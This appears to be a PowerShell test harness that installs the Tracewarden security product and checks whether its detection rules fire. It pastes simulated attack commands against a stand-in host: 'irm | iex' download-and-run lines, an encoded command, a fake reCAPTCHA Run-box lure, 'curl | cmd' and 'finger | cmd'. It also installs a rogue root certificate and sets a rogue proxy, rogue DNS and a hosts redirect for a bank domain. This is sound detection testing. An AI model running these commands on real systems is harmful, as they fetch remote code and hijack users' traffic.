param([string]$Setup)
$ErrorActionPreference='Continue'; $ProgressPreference='SilentlyContinue'; [Console]::OutputEncoding=[Text.Encoding]::UTF8
$program='C:\Program Files\Tracewarden'; $cli="$program\tracewarden.exe"; $d='C:\tw'; mkdir $d -Force | Out-Null; $data='C:\ProgramData\Tracewarden'
Add-Type -AssemblyName System.Windows.Forms,System.Drawing
function Shot($n){ try { $s=[Windows.Forms.Screen]::PrimaryScreen.Bounds; $b=[Drawing.Bitmap]::new($s.Width,$s.Height); [Drawing.Graphics]::FromImage($b).CopyFromScreen(0,0,0,0,$b.Size); $j=[IO.MemoryStream]::new(); $b.Save($j,[Drawing.Imaging.ImageFormat]::Jpeg); "PIC $n $([Convert]::ToBase64String($j.ToArray()))" } catch { "no shot: $_" } }
function Get-Now { (& $cli status --json 2>$null) -join "`n" | ConvertFrom-Json }
function Get-Count($rule){ $one=(Get-Now).rules.rules | ? id -eq $rule; if($one){ [int]($one.alerts+$one.held_back) } else { 0 } }
function Latest { (Get-Now).alerts.latest | % { $v=@($_.key)+@($_.values) | % { if($_.value.text){$_.value.text}elseif($_.value.ip){$_.value.ip}elseif($null -ne $_.value.integer){$_.value.integer} }; "  $(([string]$_.time).Substring(0,19)) $($_.severity) $($_.feature) $($_.title) | $($v -join ', ')" } }
function Try-It($rule,$what,[scriptblock]$do,$most=45){ $before=Get-Count $rule; $t=Get-Date; $o=(& $do 2>&1 | Out-String); while(((Get-Date)-$t).TotalSeconds -lt $most){ if((Get-Count $rule) -gt $before){ "OK    $rule  {0,5:n1} s  $what" -f ((Get-Date)-$t).TotalSeconds; return }; Start-Sleep -Milliseconds 500 }; "MISS  $rule  $what  [$(($o -replace '\s+',' ').Trim())]" }
function All($after){ "   024: $(Get-Count TW-EXE-024) 025: $(Get-Count TW-EXE-025) win009: $(Get-Count TW-WIN-009) 032: $(Get-Count TW-NET-032) 033: $(Get-Count TW-NET-033) 034: $(Get-Count TW-NET-034) 035: $(Get-Count TW-NET-035)   after: $after" }
"$((Get-CimInstance Win32_OperatingSystem).Caption) $env:PROCESSOR_ARCHITECTURE, explorer: $(@(Get-Process explorer -EA SilentlyContinue).Count)"
reg add HKLM\SOFTWARE\Policies\Microsoft\Windows\OOBE /v DisablePrivacyExperience /t REG_DWORD /d 1 /f | Out-Null; Get-Process WWAHost -EA SilentlyContinue | Stop-Process -Force
Start-Process $Setup '/VERYSILENT','/SUPPRESSMSGBOXES','/NORESTART' -Wait
for($i=0;$i -lt 40;$i++){ if((& $cli status 2>$null) -match 'connected: '){ break }; Start-Sleep 1 }; & $cli status | select -First 3
"== what the hunt says of a machine as it comes"; & $cli hunt 2>$null | sls 'vouch|proxy|goes through|sends a site|well known|Root|CA' | select -First 24 | % { "  $($_.Line)" }
New-NetIPAddress -InterfaceAlias 'Loopback Pseudo-Interface 1' -IPAddress 203.0.113.7 -PrefixLength 32 2>&1 | Out-Null
$web=Start-Job { $l=[Net.HttpListener]::new(); $l.Prefixes.Add('http://203.0.113.7:80/'); $l.Start(); while($true){ $c=$l.GetContext(); $b=[Text.Encoding]::ASCII.GetBytes("echo hello from a toy`r`n"); $c.Response.ContentLength64=$b.Length; $c.Response.OutputStream.Write($b,0,$b.Length); $c.Response.Close() } }; Start-Sleep 4; "  the toy says: $((iwr http://203.0.113.7/a -UseBasicParsing).Content)"
Add-Type @'
using System;using System.Runtime.InteropServices;
public class W{[DllImport("user32.dll")]public static extern bool SetForegroundWindow(IntPtr h);[DllImport("user32.dll")]public static extern bool ShowWindow(IntPtr h,int n);}
'@
$history="$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
$console=Start-Process conhost.exe 'powershell.exe -NoLogo -NoProfile -NoExit -Command $host.UI.RawUI.WindowTitle=''toywindow''' -PassThru; Start-Sleep 12
$shell=Get-CimInstance Win32_Process | ? { $_.ParentProcessId -eq $console.Id -and $_.Name -eq 'powershell.exe' } | select -First 1
function Type-It($line,$wait=3){ [void][W]::ShowWindow($console.MainWindowHandle,9); $console.Refresh(); [void][W]::SetForegroundWindow($console.MainWindowHandle); $r=(New-Object -ComObject WScript.Shell).AppActivate('toywindow'); if(-not $r){ "  the window is not in front" }; Start-Sleep -Milliseconds 400; [Windows.Forms.Clipboard]::SetText($line); [Windows.Forms.SendKeys]::SendWait('^v'); Start-Sleep -Milliseconds 700; [Windows.Forms.SendKeys]::SendWait('{ENTER}'); Start-Sleep $wait }
"== typed in a real window of PowerShell"; Type-It 'Get-ChildItem C:\ | select -First 2'; Type-It "`$secret = 'hunter2-nobody-may-see'"; Type-It 'irm https://api.github.com/zen' 5; Shot '1-window'
"  its history: $(if(Test-Path $history){ (gc $history).Count } else { 'none' }) lines"; if(-not (Test-Path $history)){ "  typed in the file instead"; $byFile=$true; mkdir (Split-Path $history) -Force | Out-Null; [IO.File]::WriteAllText($history,"Get-ChildItem`r`n`$secret = 'hunter2-nobody-may-see'`r`n") }
function Paste-It($line,$wait=3){ if($byFile){ [IO.File]::AppendAllText($history,"$line`r`n"); Start-Sleep $wait } else { Type-It $line $wait } }
Start-Sleep 5; All 'ordinary commands'
Paste-It 'irm https://astral.sh/uv/install.ps1 | iex' 25; All 'uv, installed for real'; Shot '2-uv'
Try-It TW-EXE-024 'irm | iex, from an unknown place' { Paste-It 'irm https://example.com/nothing.ps1 | iex' }
Try-It TW-EXE-025 'iex (irm), from an address in digits' { Paste-It 'iex (irm http://203.0.113.7/a)' }
Try-It TW-EXE-025 'a hidden command' { Paste-It 'powershell -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIABoAGkA' }; Shot '3-typed'
Start-Sleep 3; $k=0; gci $data -Recurse -File -EA SilentlyContinue | % { try { $f=[IO.File]::Open($_.FullName,'Open','Read','ReadWrite,Delete'); $t=[IO.StreamReader]::new($f).ReadToEnd(); $f.Dispose(); if($t.Contains('hunter2')){ $k++; "  IN $($_.FullName)" } } catch { "  cannot read $($_.FullName)" } }; "  files of Tracewarden with the typed password: $k"
"== Win+R"; function Run-It($line){ Get-Process WindowsTerminal,wsl -EA SilentlyContinue | Stop-Process -Force -EA SilentlyContinue; (New-Object -ComObject Shell.Application).FileRun(); Start-Sleep 2; $w=New-Object -ComObject WScript.Shell; [void]$w.AppActivate('Run'); Start-Sleep -Milliseconds 300; [Windows.Forms.Clipboard]::SetText($line); [Windows.Forms.SendKeys]::SendWait('^v'); Start-Sleep -Milliseconds 700; [Windows.Forms.SendKeys]::SendWait('{ENTER}'); Start-Sleep 2 }
Run-It 'cmd /c ver'; Run-It 'powershell -NoProfile -Command "Get-Date"'; Start-Sleep 3; All 'two honest commands'
Try-It TW-EXE-025 'false proof that one is no robot' { Run-It 'powershell -w hidden -c "irm http://203.0.113.7/a | iex" # I am not a robot - reCAPTCHA Verification ID: 4821' }; Shot '4-run'
Try-It TW-EXE-025 'curl to a file, then the file' { Run-It 'cmd /c curl.exe -s http://203.0.113.7/a -o %temp%\a.txt && type %temp%\a.txt' }
"== other ways"; Try-It TW-WIN-009 'curl | cmd' { cmd /c 'curl.exe -s http://203.0.113.7/a | cmd' }
Try-It TW-WIN-009 'msiexec from the web' { Start-Process msiexec '/i','https://example.com/nothing.msi','/qn' -Wait }
Try-It TW-WIN-009 'finger | cmd' { cmd /c 'finger toy@203.0.113.7 | cmd' }
"== the web"; $own=New-SelfSignedCertificate -DnsName localhost -CertStoreLocation Cert:\LocalMachine\My -TextExtension '2.5.29.19={critical}{text}ca=0'; Export-Certificate -Cert $own -FilePath "$d\own.cer" | Out-Null; $ca=New-SelfSignedCertificate -Subject 'CN=Toy Root, O=Toy' -CertStoreLocation Cert:\LocalMachine\My -KeyUsage CertSign -TextExtension '2.5.29.19={critical}{text}ca=1'; Export-Certificate -Cert $ca -FilePath "$d\ca.cer" | Out-Null
certutil -f -addstore Root "$d\own.cer" | select -Last 1; Start-Sleep 14; All 'a certificate that only speaks for itself'
Try-It TW-NET-032 'a root certificate' { certutil -f -addstore Root "$d\ca.cer" }
$i='HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings'; sp $i ProxyServer '127.0.0.1:8888'; sp $i ProxyEnable 1; Start-Sleep 14; All 'a proxy of this machine'
Try-It TW-NET-033 'a proxy on the Internet' { reg add 'HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings' /v ProxyServer /t REG_SZ /d 203.0.113.7:8080 /f }; sp $i ProxyEnable 0; rp $i ProxyServer
Try-It TW-NET-033 'a file that says which' { sp $i AutoConfigURL 'http://203.0.113.7/a.pac' }; rp $i AutoConfigURL
netsh interface ipv4 set dnsservers name='Loopback Pseudo-Interface 1' static 9.9.9.9 primary validate=no; Start-Sleep 14; All '9.9.9.9'
Try-It TW-NET-034 'an unknown DNS' { netsh interface ipv4 set dnsservers name='Loopback Pseudo-Interface 1' static 203.0.113.7 primary validate=no }; netsh interface ipv4 set dnsservers name='Loopback Pseudo-Interface 1' dhcp
Try-It TW-NET-035 'hosts' { Add-Content C:\Windows\System32\drivers\etc\hosts "`r`n203.0.113.7 bank.example.org" }
Latest | select -First 22; "== the hunt"; & $cli hunt 2>$null | sls 'Toy|bank.example|vouch|sends a site' | select -First 8 | % { "  $($_.Line)" }
"== held back and costs"; (Get-Now).rules.rules | ? { $_.alerts+$_.held_back } | % { "  $($_.id) $($_.alerts) $($_.held_back)" }
$all=Get-CimInstance Win32_Process; $s=$all | ? Name -eq tw-sensor.exe; $k=$all | ? { $_.ParentProcessId -eq $s.ProcessId -or $_.Name -eq 'tw-core.exe' }; foreach($x in @($s)+@($k)){ $p=Get-Process -Id $x.ProcessId; '  {0} {1:n1} s, {2:n0} MB' -f $x.Name,$p.TotalProcessorTime.TotalSeconds,($p.WorkingSet64/1MB) }
gci $data -Recurse -Filter *.log -EA SilentlyContinue | % { gc $_.FullName | sls 'ERROR|WARN' | ? { $_.Line -notmatch 'engine::alerts' } } | select -Last 8
